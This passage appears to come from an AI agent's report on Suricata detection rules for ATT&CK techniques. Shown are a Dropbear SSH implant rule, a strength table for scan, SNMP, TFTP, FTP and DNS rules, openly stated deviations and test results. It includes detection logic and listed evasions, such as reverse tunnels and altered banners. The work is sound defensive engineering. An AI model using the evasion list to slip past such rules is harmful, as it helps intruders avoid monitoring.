- CVE: none found — searched: the ATT&CK page; fast flux exploits no vulnerability

### Rule 1094602 — T1200 Hardware Additions (embedded SSH server)

**Attack.** The attacker adds a small device to the network, an implant board or rogue appliance, and reaches it over SSH to run commands from inside the network. In the lab the device runs the Dropbear SSH server, as many embedded boards do.

**Signal.** In the SSH server-to-client identification string, the software field starts with `dropbear` (`SSH-2.0-dropbear_<version>`). It marks an embedded SSH server. That is legitimate on routers, NAS and IoT devices, so this is a **presence-only** rule: it says an embedded SSH server answered, not that the device is an implant.

**Rule logic.** `alert ssh any any -> any any` with `flow:to_client,established; ssh.software; content:"dropbear"; nocase; startswith;` and `threshold:type limit, track by_src, count 1, seconds 3600` (one alert per server per hour).

**Look-alikes.** Every OpenWrt router, many NAS boxes, IoT cameras and BMCs run Dropbear. The OpenSSH traces (ssh-benign, scp-benign and the other 5 G4 SSH traces) gave 0. Look-alike estimate: at least one alert per hour per Dropbear device that receives SSH; on a network with embedded gear that is a steady base rate. The rule is useful only against an inventory of expected embedded SSH servers.

**Evasions.** An implant running OpenSSH (the README notes a Raspberry-Pi-style implant could), a modified banner, an implant that calls out (reverse tunnel) so no server banner reaches the network, or a protocol other than SSH.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1200/ — Hardware Additions: devices introduced into a network for access, including network taps and implants.
- Attack: https://raw.githubusercontent.com/mkj/dropbear/DROPBEAR_2022.83/sysoptions.h — line 10 `#define LOCAL_IDENT "SSH-2.0-dropbear_" DROPBEAR_VERSION`.
- Attack: https://www.rfc-editor.org/rfc/rfc4253.txt — section 4.2, the protocol version exchange `SSH-protoversion-softwareversion`.
- Detection: https://attack.mitre.org/techniques/T1200/ — detection strategy DET0069 "Detect unauthorized or suspicious Hardware Additions (USB/Thunderbolt/Network)"; mitigation: restrict DHCP to registered devices.

**References.**
- ATT&CK: T1200 https://attack.mitre.org/techniques/T1200/ — Hardware Additions
- CAPEC: none found — searched: the ATT&CK T1200 page
- CVE: none found — searched: the ATT&CK page; no vulnerability is exploited

## Rules by strength

| Rule | Strength | Class | Look-alike scenarios | Look-alike estimate |
|---|---|---|---|---|
| 1094590 | signature | — | none of its class (internet-scan, tls-retry-reset, tls-retry-reset-nat as extra: 0) | authorised nmap SYN scans with default options alert like hostile ones |
| 1094591 | signature | — | none of its class | only tools copying snmp_enum's ifTable column order |
| 1094592 | threshold | — | none of its class | every NMS that walks a table with community public: one alert per walk above 30 GetNext in 10 s |
| 1094593 | heuristic | — | none of its class | every HTTP upload (POST/PUT body over 512 bytes) to 8080, e.g. through 8080 web proxies, and every non-HTTP non-TLS service on 8080: frequent where uploads are proxied on 8080; bounded by 1 alert per source per 60 s |
| 1094594 | policy | — | none of its class | every IOS image upload over TFTP (planned upgrades) |
| 1094595 | policy | — | none of its class | every IOS netboot or image fetch over TFTP |
| 1094596 | signature | — | none of its class | servers with the exact Metasploit banner and 331 texts only |
| 1094598 | policy | file-download-policy | http-exe-download (extra): 0 alerts | every .exe RETR over cleartext FTP (software mirrors) |
| 1094599 | policy | file-download-policy | http-exe-download (extra): 0 alerts | every .exe STOR over cleartext FTP |
| 1094600 | heuristic | file-download-policy | http-exe-download (extra): 0 alerts | every MZ executable on FTP passive or active data (ftp-c2-download extra: 1), plus any high-port TCP segment that starts with "MZ" by chance (RDP on 3389, TLS on non-443 ports, P2P, backup): rare per flow, but no allow-list exists |
| 1094601 | heuristic | dns-heuristic | dns-cdn (extra): 6 alerts | every multi-address short-TTL answer (CDN, load-balanced apex): hundreds to thousands a day on a busy network |
| 1094602 | presence-only | — | none of its class | every Dropbear device answering SSH (OpenWrt, NAS, IoT, BMC): about one alert per device per hour |

## Captures with no rule

- **T1021.004-Remote_Services-SSH, T1001.002-Data_Obfuscation-SSH, T1599.001-Network_Boundary_Bridging-SSH1 and T1599.001-Network_Boundary_Bridging-SSH2:** no rule. Each is an ordinary SSH-2 session between OpenSSH 9.6p1 peers. The commands (iptables, interactive PTY) and the file contents (the steghide JPEG) are encrypted after key exchange. Banners, KEXINIT and HASSH are identical to the benign SSH traces, and sizes differ by under 0.2 kB (scp-stego-jpg against scp-benign). The only possible rule would alert on every SSH session, which is presence-only and would fail its own benign traces (ssh-benign, scp-benign). Host or peer novelty (a new SSH pair) needs a learned baseline, which Suricata cannot build from a trace (feasibility.md, *Known limits*). 1094602 gave 0 alerts on all four traces (OpenSSH server).
- **T1018 nmap-sweep variant (ARP only):** not covered. Suricata 7.0.17 has no ARP rule protocol or keyword (`suricata.sh keywords` lists none). 1094590 covers the capture's TCP form (nmap-scan), which the capture's protocol column (TCP) names.

## Assumptions

- **T1018:** the protocol column says TCP, so the target is nmap's TCP SYN scan (`nmap-scan`), not the ARP sweep. T1046 is cited alongside because the dataset row says "Service and port discovery".
- **T1011:** the capture metadata fixes port 8080, so the rule is port-scoped. No HOME_NET or EXTERNAL_NET direction is used, so the rule fires whatever the internal/external split.
- **T1542.005:** "spoofing a TFTP server" is read as a device fetching or writing an OS image from a rogue server, as in the lab README. Only Cisco IOS image naming is covered.
- **T1200:** this follows the lab's modelling choice, an added device running Dropbear. The capture metadata does not say which SSH server the device runs.

## Deviations

- **No git commands** at all, per the brief, except one read-only `git log --oneline -3` in the DGX SRG clone to record its head (`b2b91ce`). The skill's repo sync (Step 0), Step 7 (`register_test.sh`/`regression.sh` into `tests/`) and Step 9 (PR) were skipped. Rule files live in `rules-suricata/`, not `$R/rules/`, and the orchestrator commits.
- **Container label:** the brief gives a bare label `attack-us26-b3r-suricata-g4`, but `srg_docker.sh` requires `key=value`. I used `attack-us26-b3r=suricata-g4` (SRG_DOCKER_LABEL and `--label`) with `SRG_MAX_CONTAINERS=3`/`--max-parallel 3`.
- **Capture profiles:** `--profiles rule-test` ran per file with only the file's own G4 attack and benign traces (the profiled copies already sat in each lab's `out/profiles/`; the benign-noise and look-alike traces have no profiles). Every file gives `RESULT PASS`, with the checksum-bad and pcapng copies matching the original in both modes. NOTE: on the TCP-flow rules (1094593, 1094596/1094598, 1094599/1094600, 1094602) the original lab traces give 0 alerts in Suricata's default `checksum-checks auto` mode because the lab captures carry offloaded (bad) TCP checksums. These rules need `-k none` when replaying these traces. The UDP rules (SNMP, TFTP, DNS) and the stateless SYN rule are unaffected. Evidence: `evidence/<sid>/profiles/`.
- **Existing-rule comparison** (skill Step 6.5) was not run: ET 2009582 (nmap window 1024) and ET 2014906 (.exe RETR) were not replayed on the same traces.
- **No new cyberlab missions:** all traces are the batch-3 G4 lab traces and the shared default set. A cyberlab mission per rule (Step 4.1) was not built.
- **Research notes:** there is no `$WORK/research.md` or `attack-signal.md`. The seven parts and the sources live in this report and in the rule headers, and `check_attack_signal.py` was run on the report and rules (below).
- **Several rules per file:** 1094591 (+1094592), 1094594 (+1094595), 1094596 (+1094598) and 1094599 (+1094600). Each file's first `Strength:` line is its lead sid's. A `Strength of sid N:` comment gives the other rule's strength, and the *Rules by strength* table lists every alerting sid. Sids 1094597, 1094603 and 1094604 were helpers in earlier iterations, removed because flowbits set by content helpers never reached the packet rules in this setup (Iterations). They are free.
- **Source pins:** the nmap lines cite master at commit f08261e3. The lab ran nmap 7.94SVN, and the GitHub mirror has no V7.94 tag, but ET 2009582 (2010) shows the same window-1024 default. The Cisco naming page was fetched with the TinyFish fetch tool (curl got 403 from cisco.com). The Wikipedia MZ page stands in for the MZ magic, because Microsoft's PE format page does not spell out the bytes.

## Check

`python3 -I skills/suricata-rule-generator/scripts/check_attack_signal.py --report rulegen/suricata-G4.md --rule <each of the 8 rule files> --require-strength` gives 169 PASS lines, 0 FAIL and `RESULT PARTIAL` (exit 3). The PARTIAL is one line: rule 1094601 (heuristic) still alerts on its look-alike `dns-cdn` (6 alerts, declared). There are two WARNs: the Cisco naming page (1094594) and the Wikipedia MZ page (1094599) have no numbered line or section to cite.

**Rule file sha256** (the Mac repo files and the DGX work-dir copies are identical):

```
011977edaf50833633e34bebddd42a0df21888f90687112e89878e04cbb0f0df  1094590.T1018-Remote_System_Discovery-TCP.rules
2c4e2879b3c2ddf9f64a04ecd4cdb9c5fa0edcda9c3590dcdb2d6c22595beeec  1094591.T1602.001-Data_from_Configuration_Repository-SNMP.rules
1c8f9d77d1f320eca777a540b09ea2eb7866e419c83ed48f735f49b42216a3b9  1094593.T1011-Exfiltration_Over_Other_Network_Medium-TCP.rules
c26b3ac8f7f85aa5cd232543ae91d32bb82f0920b0087eb163ebf5d1b358f47e  1094594.T1542.005-Pre-OS_Boot-TFTP.rules
db35398d3f4cbaa13705089d49715281eeb24f6a29406f43d4abcd2cf097ba0c  1094596.T1105-Ingress_Tool_Transfer-FTP.rules
5dbea1ff1604dacccff13b0605722ec477419d749921aeafa924ce40b99e5dce  1094599.T1570-Lateral_Tool_Transfer-FTP.rules
71c6b5dd3e7f5fc133a54622528360430511189a70c40e5d42f5739ea4001c76  1094601.T1568.001-Dynamic_Resolution-DNS.rules
88472dc7c5ad211b63c594e187895d72fde5c7f6cf021bae868d74a076eecca5  1094602.T1200-Hardware_Additions-SSH.rules
```

**Gate verdict:** every rule file is `RESULT PASS` in `test_rule.sh`, with 0 alerts on every gating benign trace (own benign, the attached default-set scenarios, batch-2 negatives). Overall run: PARTIAL (1094601 look-alike, Step 7 skipped).
